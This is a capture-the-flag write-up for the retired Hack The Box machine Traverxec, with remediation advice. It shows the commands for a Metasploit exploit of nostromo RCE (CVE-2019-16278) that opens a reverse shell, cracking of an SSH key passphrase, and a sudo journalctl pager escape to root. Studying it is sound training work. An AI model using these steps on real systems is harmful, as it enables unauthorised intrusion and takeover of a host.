# HackTheBox — Traverxec

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Linux (Debian)
**Target IP:** 10.10.10.165 *(HTB-assigned, changes per instance)*
**Skills:** Nostromo web server RCE (CVE-2019-16278), password/SSH key cracking, sudo + `journalctl`/pager (`less`) privilege escalation via GTFOBins

> This box is **retired** on HTB, so this writeup is safe to publish per HTB's content policy. Flag values and credentials have been redacted below — only the method is shown.

## Summary

Traverxec is an easy-rated Linux machine running the lightweight **nostromo** web server, version 1.9.6, which is vulnerable to a well-known unauthenticated remote code execution bug. Exploiting it with a Metasploit module provides an initial foothold as `www-data`. From there, an exposed `.htpasswd` hash and an encrypted SSH private key belonging to `david` are recovered and cracked, providing SSH access. Root is obtained by abusing a sudo-permitted `journalctl` command that pipes its output through `less` (via `cat`, indirectly), a classic GTFOBins pager escape.

## Enumeration

### Nmap

```
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u1 (protocol 2.0)
80/tcp open  http    nostromo 1.9.6
```

The HTTP service fingerprinted as **nostromo 1.9.6**, an uncommon, lightweight web server — immediately worth checking for known vulnerabilities.

## Initial Access

### CVE-2019-16278 — Nostromo RCE

Nostromo versions up to and including 1.9.6 are vulnerable to a directory traversal flaw in the `http_verify` function that allows an unauthenticated attacker to request arbitrary files outside the web root, and ultimately achieve remote code execution by chaining it to execute attacker-supplied scripts.

A ready-made Metasploit module exists for this vulnerability:

```
msfconsole
search nostromo
use exploit/multi/http/nostromo_code_exec
set RHOSTS 10.10.10.165
set LHOST <attacker-ip>
run
```

Running the exploit returned a shell running as **`www-data`**.

### Credential & Key Discovery

Enumerating the web server's configuration and home directories revealed an `.htpasswd` file containing a hash — though this did not lead anywhere directly useful on its own. Checking `david`'s home directory structure, an `.ssh` directory was found containing an SSH private key.

The private key was encrypted with a passphrase. It was cracked offline (e.g. with `ssh2john` + John the Ripper), recovering the passphrase, and the `.htpasswd` hash was separately cracked, recovering `david`'s password:

```
david hash : [REDACTED]
david pass : [REDACTED]
id_rsa pass : [REDACTED]
```

### SSH Access

```bash
ssh -i id_rsa david@10.10.10.165
```

This provided a shell as **`david`**, and `user.txt` was retrieved.

## Privilege Escalation

Inside `david`'s `bin` directory were two files: `server-stats.sh` and `server-stats.head`. Reading the script revealed:

```bash
#!/bin/bash
cat /home/david/bin/server-stats.head
echo "Load: `/usr/bin/uptime`"
echo " "
echo "Open nhttpd sockets: `/usr/bin/ss -H sport = 80 | /usr/bin/wc -l`"
echo "Files in the docroot: `/usr/bin/find /var/nostromo/htdocs/ | /usr/bin/wc -l`"
echo " "
echo "Last 5 journal log lines:"
/usr/bin/sudo /usr/bin/journalctl -n5 -unostromo.service | /usr/bin/cat
```

The last line runs `journalctl` with `sudo`, piping its output through `cat`. This is runnable directly (without needing the full script), and [GTFOBins](https://gtfobins.github.io/gtfobins/journalctl/) documents that `journalctl` invokes a **pager** (`less` by default) whenever its output exceeds the terminal's visible height — and that pager, inheriting `journalctl`'s elevated privileges, can be escaped to spawn a privileged shell.

### Exploitation

The terminal's row count was deliberately shrunk so that even a small amount of output would trigger the pager:

```bash
stty rows 2
```

Running the sudo-permitted command:

```bash
sudo /usr/bin/journalctl -n5 -unostromo.service
```

Because the output now exceeded the artificially small terminal height, `journalctl` invoked `less` to page it. From inside `less`, running a shell escape:

```
!/bin/sh
```

dropped into a shell running with the same privileges as the parent `journalctl` process — **root**.

`root.txt` was retrieved, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| CVE-2019-16278 (nostromo RCE) | Outdated, vulnerable nostromo web server with a directory traversal / RCE flaw | Patch nostromo to a fixed version, or replace it with a actively-maintained, widely-vetted web server |
| Crackable credentials/SSH key | Weak password and weak SSH key passphrase, both recoverable via offline cracking | Enforce strong, unique passphrases for both account passwords and private key protection |
| Sudo + pager escape (`journalctl`) | A sudo rule permitted running `journalctl`, whose default pager (`less`) can spawn an interactive shell when invoked with inherited elevated privileges | Run `journalctl` (and similar pager-invoking tools) with `--no-pager` in any sudo rule, or set `SYSTEMD_PAGER=cat`/`PAGER=cat` in the sudoers environment; more broadly, avoid granting sudo on any command that can invoke an interactive pager or editor |

## Tools Used

- `nmap` — port/service scanning
- Metasploit (`exploit/multi/http/nostromo_code_exec`) — CVE-2019-16278 exploitation
- `ssh2john` + John the Ripper / password cracking tools — recovering the SSH key passphrase and `.htpasswd` credential
- `ssh` — key-based remote access
- `stty` — manipulating terminal size to force pager invocation
- `less` (via `journalctl`) — privilege escalation shell escape (per GTFOBins)
